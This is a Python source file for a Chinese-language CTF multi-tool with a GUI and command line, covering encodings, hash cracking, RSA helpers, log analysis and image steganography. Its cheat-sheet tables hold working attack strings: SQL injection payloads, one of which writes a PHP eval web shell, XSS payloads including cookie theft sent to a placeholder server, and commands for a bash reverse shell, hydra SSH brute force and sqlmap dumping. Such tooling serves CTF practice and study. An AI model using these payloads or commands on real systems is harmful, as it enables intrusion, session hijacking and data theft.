#!/usr/bin/env python3
"""火柴 CTF 全能工具 — CLI + GUI 双模式，纯本地运行，零第三方依赖（图片 LSB 需 Pillow，可选）。

CLI:
  python ctf.py codec b64 -d ZmxhZ3t0ZXN0fQ==
  python ctf.py codec caesar --brute "Khoor"
  python ctf.py hash id 5d41402abc4b2a76b9719d911017c592
  python ctf.py hash calc hello
  python ctf.py hash crack 5d41402abc4b2a76b9719d911017c592 [-w dict.txt]
  python ctf.py rsa --p 61 --q 53 --e 17 --m 65
  python ctf.py rsa --factor 3233
  python ctf.py log access.log
  python ctf.py stego lsb image.png
  python ctf.py stego strings image.png
  python ctf.py payload [关键词]
  python ctf.py ports [关键词]
  python ctf.py cmd [关键词]
  python ctf.py gui
无参数启动 GUI。
"""
import argparse
import base64
import binascii
import hashlib
import math
import re
import sys
import urllib.parse
from collections import Counter

# ---------------------------------------------------------------- 编解码
MORSE = {
    "A": ".-", "B": "-...", "C": "-.-.", "D": "-..", "E": ".", "F": "..-.",
    "G": "--.", "H": "....", "I": "..", "J": ".---", "K": "-.-", "L": ".-..",
    "M": "--", "N": "-.", "O": "---", "P": ".--.", "Q": "--.-", "R": ".-.",
    "S": "...", "T": "-", "U": "..-", "V": "...-", "W": ".--", "X": "-..-",
    "Y": "-.--", "Z": "--..", "0": "-----", "1": ".----", "2": "..---",
    "3": "...--", "4": "....-", "5": ".....", "6": "-....", "7": "--...",
    "8": "---..", "9": "----.", ".": ".-.-.-", ",": "--..--", "?": "..--..",
    "'": ".----.", "!": "-.-.--", "/": "-..-.", "(": "-.--.", ")": "-.--.-",
    "&": ".-...", ":": "---...", ";": "-.-.-.", "=": "-...-", "+": ".-.-.",
    "-": "-....-", "_": "..--.-", '"': ".-..-.", "$": "...-..-", "@": ".--.-.",
}
RMORSE = {v: k for k, v in MORSE.items()}


def caesar(s, n):
    out = []
    for c in s:
        if c.isalpha() and c.isascii():
            base = 65 if c.isupper() else 97
            out.append(chr((ord(c) - base + n) % 26 + base))
        else:
            out.append(c)
    return "".join(out)


def rail_enc(s, r):
    if r < 2:
        return s
    rows = [""] * r
    row, step = 0, 1
    for c in s:
        rows[row] += c
        if row == 0:
            step = 1
        elif row == r - 1:
            step = -1
        row += step
    return "".join(rows)


def rail_dec(s, r):
    if r < 2:
        return s
    pos, row, step = [], 0, 1
    for _ in s:
        pos.append(row)
        if row == 0:
            step = 1
        elif row == r - 1:
            step = -1
        row += step
    counts = Counter(pos)
    rows, off = [], 0
    for i in range(r):
        rows.append(s[off:off + counts[i]])
        off += counts[i]
    idx = [0] * r
    out = []
    for p in pos:
        out.append(rows[p][idx[p]])
        idx[p] += 1
    return "".join(out)


def vigenere(s, key, direction=1):
    if not key:
        raise ValueError("维吉尼亚需要密钥 -k")
    out, j = [], 0
    for c in s:
        if c.isalpha() and c.isascii():
            base = 65 if c.isupper() else 97
            k = ord(key[j % len(key)].lower()) - 97
            out.append(chr((ord(c) - base + direction * k) % 26 + base))
            j += 1
        else:
            out.append(c)
    return "".join(out)


def codec(kind, text, decode=False, key=""):
    if kind == "b64":
        return (base64.b64decode(re.sub(r"\s", "", text)).decode("utf-8", "replace")
                if decode else base64.b64encode(text.encode()).decode())
    if kind == "hex":
        return (bytes.fromhex(re.sub(r"[^0-9a-fA-F]", "", text)).decode("utf-8", "replace")
                if decode else text.encode().hex())
    if kind == "url":
        return urllib.parse.unquote(text) if decode else urllib.parse.quote(text)
    if kind == "unicode":
        if decode:
            return re.sub(r"\\u([0-9a-fA-F]{4})", lambda m: chr(int(m.group(1), 16)), text)
        return "".join(f"\\u{ord(c):04x}" for c in text)
    if kind == "morse":
        if decode:
            return "".join(" " if w == "/" else RMORSE.get(w, "?") for w in text.split())
        return " ".join(MORSE.get(c, "/" if c == " " else "") for c in text.upper())
    if kind == "caesar":
        n = int(key) if key else 3
        return caesar(text, -n if decode else n)
    if kind == "rail":
        r = int(key) if key else 3
        return rail_dec(text, r) if decode else rail_enc(text, r)
    if kind == "vigenere":
        return vigenere(text, key, -1 if decode else 1)
    if kind == "rot13":
        return caesar(text, 13)
    if kind == "bin":
        if decode:
            return bytes(int(b, 2) for b in text.split()).decode("utf-8", "replace")
        return " ".join(f"{b:08b}" for b in text.encode())
    if kind == "rev":
        return text[::-1]
    raise ValueError(f"未知编码类型: {kind}")


# ---------------------------------------------------------------- 哈希
WEAK = ("123456 password 123456789 12345 12345678 qwerty 1234567 111111 "
        "1234567890 123123 abc123 1234 password1 iloveyou 1q2w3e4r 000000 "
        "qwerty123 zaq12wsx dragon sunshine princess letmein 654321 monkey "
        "1qaz2wsx 123321 qwertyuiop superman asdfghjkl admin root toor "
        "passw0rd P@ssw0rd flag ctf huocai 888888 666666 a123456 123qwe "
        "qwe123 test guest user changeme secret hello world").split()


def hash_identify(s):
    s = s.strip()
    out = []
    if re.fullmatch(r"[0-9a-fA-F]+", s):
        m = {32: "MD5 / NTLM", 40: "SHA-1", 56: "SHA-224", 64: "SHA-256",
             96: "SHA-384", 128: "SHA-512"}
        out.append(f"长度 {len(s)} hex → {m.get(len(s), '未知长度')}")
    if re.match(r"\$2[aby]\$", s):
        out.append("bcrypt")
    if s.startswith("$1$"):
        out.append("md5crypt")
    if s.startswith("$5$"):
        out.append("sha256crypt")
    if s.startswith("$6$"):
        out.append("sha512crypt")
    if s.startswith("$argon2"):
        out.append("Argon2")
    if re.fullmatch(r"[0-9a-fA-F]{32}:[0-9a-fA-F]+", s):
        out.append("MD5 加盐 (hash:salt)")
    return "\n".join(out) if out else "未识别：可能不是哈希，或为自定义格式"


def hash_calc(s):
    b = s.encode()
    return "\n".join(f"{name:<8} {hashlib.new(name, b).hexdigest()}"
                     for name in ("md5", "sha1", "sha256", "sha512"))


def hash_crack(target, words=None):
    target = target.strip().lower()
    for w in (words if words is not None else WEAK):
        b = w.encode()
        if target in (hashlib.md5(b).hexdigest(), hashlib.sha1(b).hexdigest(),
                      hashlib.sha256(b).hexdigest()):
            return w
    return None


# ---------------------------------------------------------------- RSA
def rsa_compute(p=None, q=None, e=65537, n=None, m=None, c=None):
    lines = []
    d = None
    if p and q:
        n = p * q
        phi = (p - 1) * (q - 1)
        d = pow(e, -1, phi)
        lines += [f"n = {n}", f"φ(n) = {phi}", f"e = {e}", f"d = {d}"]
    if m is not None and n:
        lines.append(f"c = m^e mod n = {pow(m, e, n)}")
    if c is not None and n and d:
        mm = pow(c, d, n)
        lines.append(f"m = c^d mod n = {mm}")
        try:
            h = format(mm, "x")
            if len(h) % 2:
                h = "0" + h
            lines.append(f"文本 = {bytes.fromhex(h).decode()}")
        except Exception:
            pass
    return "\n".join(lines) if lines else "需要 p、q（算 d）或 n+m（加密）"


def rsa_factor(n, limit=10_000_000):
    if n % 2 == 0:
        return 2, n // 2
    i = 3
    while i * i <= n and i < limit:
        if n % i == 0:
            return i, n // i
        i += 2
    return None


# ---------------------------------------------------------------- 日志
def log_analyze(text):
    lines = [l for l in text.splitlines() if l.strip()]
    ips = Counter(re.findall(r"\b(?:\d{1,3}\.){3}\d{1,3}\b", text)).most_common(10)
    codes = Counter(re.findall(r'"\s(\d{3})\s', text))
    paths = Counter(p.split("?")[0] for p in
                    re.findall(r'"(?:GET|POST|PUT|DELETE|HEAD|OPTIONS)\s+([^"\s]+)', text)).most_common(10)
    sus = [l for l in lines if re.search(
        r"union\s+select|or\s+1=1|<script|etc/passwd|\.\./|sqlmap|nmap|nikto|hydra|gobuster|ffuf|dirbuster",
        l, re.I)]
    flags = re.findall(r"flag\{[^}]*\}|CTF\{[^}]*\}", text, re.I)
    fmt = lambda pairs: "\n".join(f"  {k}  ×{v}" for k, v in pairs) or "  无"
    return (f"总行数 {len(lines)}\n\nTop IP:\n{fmt(ips)}\n\n"
            f"状态码: {'  '.join(f'{k}×{v}' for k, v in codes.items()) or '无'}\n\n"
            f"Top 路径:\n{fmt(paths)}\n\n可疑请求 {len(sus)} 条:\n"
            + ("\n".join(sus[:15]) or "  无")
            + f"\n\nFlag: {' '.join(flags) or '未发现'}")


# ---------------------------------------------------------------- 隐写
def img_strings(path, min_len=5):
    data = open(path, "rb").read()
    out = [m.decode() for m in re.findall(rb"[\x20-\x7e]{%d,}" % min_len, data)]
    flags = re.findall(r"flag\{[^}]*\}|CTF\{[^}]*\}", " ".join(out), re.I)
    return (f"文件 {len(data)} 字节，字符串 {len(out)} 条\n"
            f"Flag: {' '.join(flags) or '未发现'}\n" + "\n".join(out[:80]))


def lsb_extract(path):
    try:
        from PIL import Image
    except ImportError:
        return "需要 Pillow：pip install Pillow"
    img = Image.open(path).convert("RGB")
    bits = []
    for px in img.getdata():
        for ch in px:
            bits.append(ch & 1)
    byts = bytearray()
    for i in range(0, len(bits) - 7, 8):
        b = 0
        for bit in bits[i:i + 8]:
            b = (b << 1) | bit
        byts.append(b)
        if len(byts) > 200_000:
            break
    txt = bytes(byts).decode("utf-8", "replace")
    flag = re.search(r"flag\{[^}]*\}|CTF\{[^}]*\}", txt, re.I)
    printable = re.sub(r"[^\x20-\x7e\n]", "·", txt)[:2000]
    return (f"尺寸 {img.width}×{img.height}\nFlag: {flag.group(0) if flag else '未直接发现'}\n"
            f"LSB 文本预览:\n{printable}")


# ---------------------------------------------------------------- 速查数据
PAYLOADS = [
    ("SQLi", "万能登录", "' or 1=1-- -"), ("SQLi", "万能登录2", "admin'-- -"),
    ("SQLi", "联合列数", "' order by 3-- -"), ("SQLi", "联合查询", "' union select 1,2,3-- -"),
    ("SQLi", "查库名", "' union select 1,database(),3-- -"),
    ("SQLi", "查表名", "' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()-- -"),
    ("SQLi", "查列名", "' union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users'-- -"),
    ("SQLi", "报错注入", "' and extractvalue(1,concat(0x7e,database()))-- -"),
    ("SQLi", "布尔盲注", "' and (select substr(database(),1,1)='a')-- -"),
    ("SQLi", "时间盲注", "' and if(1=1,sleep(5),0)-- -"),
    ("SQLi", "读文件", "' union select 1,load_file('/etc/passwd'),3-- -"),
    ("SQLi", "写 shell", "' union select 1,'<?php @eval($_POST[1]);?>',3 into outfile '/var/www/html/shell.php'-- -"),
    ("SQLi", "绕过空格", "'/**/union/**/select/**/1,2,3-- -"),
    ("SQLi", "绕过关键字", "' uniunionon seselectlect 1,2,3-- -"),
    ("XSS", "基础弹窗", "<script>alert(1)</script>"),
    ("XSS", "img onerror", "<img src=x onerror=alert(1)>"),
    ("XSS", "svg onload", "<svg onload=alert(1)>"),
    ("XSS", "属性逃逸", '\"><script>alert(1)</script>'),
    ("XSS", "javascript伪协议", "<a href=javascript:alert(1)>click</a>"),
    ("XSS", "大小写绕过", "<ScRiPt>alert(1)</ScRiPt>"),
    ("XSS", "cookie外带", "<script>fetch('http://你的服务器/?c='+document.cookie)</script>"),
]
PORTS = [(21, "FTP"), (22, "SSH"), (23, "Telnet"), (25, "SMTP"), (53, "DNS"),
         (80, "HTTP"), (110, "POP3"), (111, "RPC"), (135, "MSRPC"), (139, "NetBIOS"),
         (143, "IMAP"), (443, "HTTPS"), (445, "SMB"), (993, "IMAPS"), (995, "POP3S"),
         (1433, "MSSQL"), (1521, "Oracle"), (2049, "NFS"), (3306, "MySQL"), (3389, "RDP"),
         (5432, "PostgreSQL"), (5900, "VNC"), (5985, "WinRM"), (6379, "Redis"),
         (7001, "WebLogic"), (8000, "HTTP-alt"), (8080, "HTTP-proxy/Tomcat"),
         (8443, "HTTPS-alt"), (8888, "HTTP-alt"), (9000, "PHP-FPM"), (9200, "Elasticsearch"),
         (11211, "Memcached"), (27017, "MongoDB")]
CMDS = [
    ("nmap 全端口", "nmap -p- --min-rate 1000 -T4 目标"),
    ("nmap 服务版本", "nmap -sV -sC -p 端口 目标"),
    ("nmap UDP", "nmap -sU --top-ports 100 目标"),
    ("sqlmap 探测", 'sqlmap -u "URL?id=1" --batch'),
    ("sqlmap 脱库", 'sqlmap -u "URL?id=1" -D 库 -T 表 --dump'),
    ("hydra SSH", "hydra -l root -P 字典 ssh://目标"),
    ("john 破解", "john --wordlist=rockyou.txt hash.txt"),
    ("hashcat MD5", "hashcat -m 0 hash.txt rockyou.txt"),
    ("hashcat NTLM", "hashcat -m 1000 hash.txt rockyou.txt"),
    ("binwalk", "binwalk -e 文件"), ("foremost", "foremost -i 文件 -o out"),
    ("strings", "strings -n 6 文件 | grep -i flag"),
    ("exiftool", "exiftool 图片"), ("steghide 提取", "steghide extract -sf 图片"),
    ("zsteg", "zsteg -a 图片.png"),
    ("gobuster 目录", "gobuster dir -u URL -w 字典"),
    ("ffuf 目录", "ffuf -u URL/FUZZ -w 字典"),
    ("nc 监听", "nc -lvnp 4444"),
    ("反弹 shell", "bash -i >& /dev/tcp/你的IP/4444 0>&1"),
    ("python http", "python3 -m http.server 8000"),
    ("curl 看头", "curl -I URL"),
]


def cheat(rows, query=""):
    q = query.lower()
    sel = [r for r in rows if q in " ".join(map(str, r)).lower()]
    return "\n".join("  ".join(map(str, r)) for r in sel) or "无匹配"


# ---------------------------------------------------------------- GUI
def run_gui():
    import tkinter as tk
    from tkinter import filedialog, messagebox, ttk

    root = tk.Tk()
    root.title("火柴 CTF 全能工具")
    root.geometry("860x620")
    style = ttk.Style(root)
    try:
        style.theme_use("clam")
    except tk.TclError:
        pass
    nb = ttk.Notebook(root)
    nb.pack(fill="both", expand=True, padx=8, pady=8)

    def tab(name):
        f = ttk.Frame(nb, padding=12)
        nb.add(f, text=name)
        return f

    def out_box(parent):
        t = tk.Text(parent, height=12, wrap="word", font=("Consolas", 10))
        t.pack(fill="both", expand=True, pady=6)
        return t

    def show(t, s):
        t.delete("1.0", "end")
        t.insert("1.0", s)

    # 编解码
    f = tab("编解码")
    inp = tk.Text(f, height=4, font=("Consolas", 10)); inp.pack(fill="x")
    inp.insert("1.0", "ZmxhZ3t0ZXN0fQ==")
    row = ttk.Frame(f); row.pack(fill="x", pady=4)
    kind = ttk.Combobox(row, values=["b64", "hex", "url", "unicode", "morse", "caesar",
                                     "rail", "vigenere", "rot13", "bin", "rev"], state="readonly")
    kind.set("b64"); kind.pack(side="left")
    key = ttk.Entry(row, width=18); key.pack(side="left", padx=6)
    ttk.Label(row, text="密钥/移位/栏数").pack(side="left")
    out = out_box(f)
    def do_codec(decode):
        try:
            show(out, codec(kind.get(), inp.get("1.0", "end").strip(), decode, key.get().strip()))
        except Exception as e:
            messagebox.showerror("错误", str(e))
    ttk.Button(row, text="编码 →", command=lambda: do_codec(False)).pack(side="left", padx=4)
    ttk.Button(row, text="← 解码", command=lambda: do_codec(True)).pack(side="left")
    ttk.Button(row, text="凯撒爆破", command=lambda: show(
        out, "\n".join(f"移位 {i}: {caesar(inp.get('1.0','end').strip(), i)}" for i in range(1, 26)))
    ).pack(side="left", padx=4)

    # 哈希
    f = tab("哈希")
    hin = ttk.Entry(f); hin.pack(fill="x"); hin.insert(0, "5d41402abc4b2a76b9719d911017c592")
    hout = out_box(f)
    row = ttk.Frame(f); row.pack(fill="x")
    ttk.Button(row, text="识别", command=lambda: show(hout, hash_identify(hin.get()))).pack(side="left")
    ttk.Button(row, text="计算", command=lambda: show(hout, hash_calc(hin.get()))).pack(side="left", padx=4)
    ttk.Button(row, text="字典破解", command=lambda: show(
        hout, (lambda w: f"✅ 破解成功：{w}" if w else "❌ 内置字典未命中")(hash_crack(hin.get())))).pack(side="left")

    # RSA
    f = tab("RSA")
    entries = {}
    for label in ("p", "q", "e", "n", "m", "c"):
        r = ttk.Frame(f); r.pack(fill="x", pady=2)
        ttk.Label(r, text=label, width=4).pack(side="left")
        entries[label] = ttk.Entry(r); entries[label].pack(side="left", fill="x", expand=True)
    entries["e"].insert(0, "65537")
    rout = out_box(f)
    def do_rsa():
        try:
            v = {k: (int(e.get()) if e.get().strip() else None) for k, e in entries.items()}
            show(rout, rsa_compute(p=v["p"], q=v["q"], e=v["e"] or 65537, n=v["n"], m=v["m"], c=v["c"]))
        except Exception as e:
            messagebox.showerror("错误", str(e))
    def do_factor():
        try:
            n = int(entries["n"].get())
            r = rsa_factor(n)
            show(rout, f"n = {r[0]} × {r[1]}" if r else "试除未分解，大 n 用 factordb/yafu")
            if r:
                entries["p"].delete(0, "end"); entries["p"].insert(0, r[0])
                entries["q"].delete(0, "end"); entries["q"].insert(0, r[1])
        except Exception as e:
            messagebox.showerror("错误", str(e))
    row = ttk.Frame(f); row.pack(fill="x")
    ttk.Button(row, text="计算", command=do_rsa).pack(side="left")
    ttk.Button(row, text="分解 n", command=do_factor).pack(side="left", padx=4)

    # 日志
    f = tab("日志分析")
    lin = tk.Text(f, height=8, font=("Consolas", 9)); lin.pack(fill="x")
    lout = out_box(f)
    ttk.Button(f, text="分析", command=lambda: show(lout, log_analyze(lin.get("1.0", "end")))).pack()

    # 隐写
    f = tab("图片隐写")
    sout = out_box(f)
    def pick(fn):
        path = filedialog.askopenfilename(filetypes=[("图片", "*.png *.jpg *.jpeg *.bmp *.gif"), ("全部", "*.*")])
        if path:
            try:
                show(sout, fn(path))
            except Exception as e:
                messagebox.showerror("错误", str(e))
    row = ttk.Frame(f); row.pack(fill="x")
    ttk.Button(row, text="LSB 提取", command=lambda: pick(lsb_extract)).pack(side="left")
    ttk.Button(row, text="strings", command=lambda: pick(img_strings)).pack(side="left", padx=4)

    # 速查
    for name, rows in (("Payload", PAYLOADS), ("端口", PORTS), ("命令", CMDS)):
        f = tab(name)
        q = ttk.Entry(f); q.pack(fill="x")
        t = out_box(f)
        show(t, cheat(rows))
        q.bind("<KeyRelease>", lambda e, rows=rows, q=q, t=t: show(t, cheat(rows, q.get())))

    ttk.Label(root, text="仅供学习与授权安全测试 · 纯本地运行").pack(pady=4)
    root.mainloop()


# ---------------------------------------------------------------- CLI
def main(argv=None):
    ap = argparse.ArgumentParser(prog="ctf", description="火柴 CTF 全能工具（CLI+GUI）")
    sub = ap.add_subparsers(dest="cmd")

    p = sub.add_parser("codec", help="编码/解码")
    p.add_argument("kind", choices=["b64", "hex", "url", "unicode", "morse", "caesar",
                                    "rail", "vigenere", "rot13", "bin", "rev"])
    p.add_argument("text")
    p.add_argument("-d", "--decode", action="store_true")
    p.add_argument("-k", "--key", default="")
    p.add_argument("--brute", action="store_true", help="凯撒爆破 25 种移位")

    p = sub.add_parser("hash", help="哈希识别/计算/破解")
    p.add_argument("action", choices=["id", "calc", "crack"])
    p.add_argument("value")
    p.add_argument("-w", "--wordlist", help="字典文件（每行一个）")

    p = sub.add_parser("rsa", help="RSA 计算/分解")
    for a in ("--p", "--q", "--e", "--n", "--m", "--c"):
        p.add_argument(a, type=int)
    p.add_argument("--factor", type=int, help="分解 n")

    p = sub.add_parser("log", help="日志/流量分析")
    p.add_argument("file", nargs="?", help="日志文件，缺省读 stdin")

    p = sub.add_parser("stego", help="图片隐写")
    p.add_argument("action", choices=["lsb", "strings"])
    p.add_argument("file")

    for name, help_ in (("payload", "SQL注入/XSS 速查"), ("ports", "端口速查"), ("cmd", "命令速查")):
        p = sub.add_parser(name, help=help_)
        p.add_argument("query", nargs="?", default="")

    sub.add_parser("gui", help="启动图形界面")
    args = ap.parse_args(argv)

    try:
        if args.cmd in (None, "gui"):
            run_gui()
        elif args.cmd == "codec":
            if args.brute:
                for i in range(1, 26):
                    print(f"移位 {i}: {caesar(args.text, i)}")
            else:
                print(codec(args.kind, args.text, args.decode, args.key))
        elif args.cmd == "hash":
            if args.action == "id":
                print(hash_identify(args.value))
            elif args.action == "calc":
                print(hash_calc(args.value))
            else:
                words = None
                if args.wordlist:
                    words = [l.strip() for l in open(args.wordlist, encoding="utf-8", errors="ignore") if l.strip()]
                w = hash_crack(args.value, words)
                print(f"✅ 破解成功：{w}" if w else "❌ 字典未命中")
        elif args.cmd == "rsa":
            if args.factor:
                r = rsa_factor(args.factor)
                print(f"n = {r[0]} × {r[1]}" if r else "试除未分解，大 n 用 factordb/yafu")
            else:
                print(rsa_compute(p=args.p, q=args.q, e=args.e or 65537,
                                  n=args.n, m=args.m, c=args.c))
        elif args.cmd == "log":
            text = open(args.file, encoding="utf-8", errors="ignore").read() if args.file else sys.stdin.read()
            print(log_analyze(text))
        elif args.cmd == "stego":
            print(lsb_extract(args.file) if args.action == "lsb" else img_strings(args.file))
        elif args.cmd == "payload":
            print(cheat(PAYLOADS, args.query))
        elif args.cmd == "ports":
            print(cheat(PORTS, args.query))
        elif args.cmd == "cmd":
            print(cheat(CMDS, args.query))
    except (ValueError, binascii.Error) as e:
        print(f"错误：{e}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
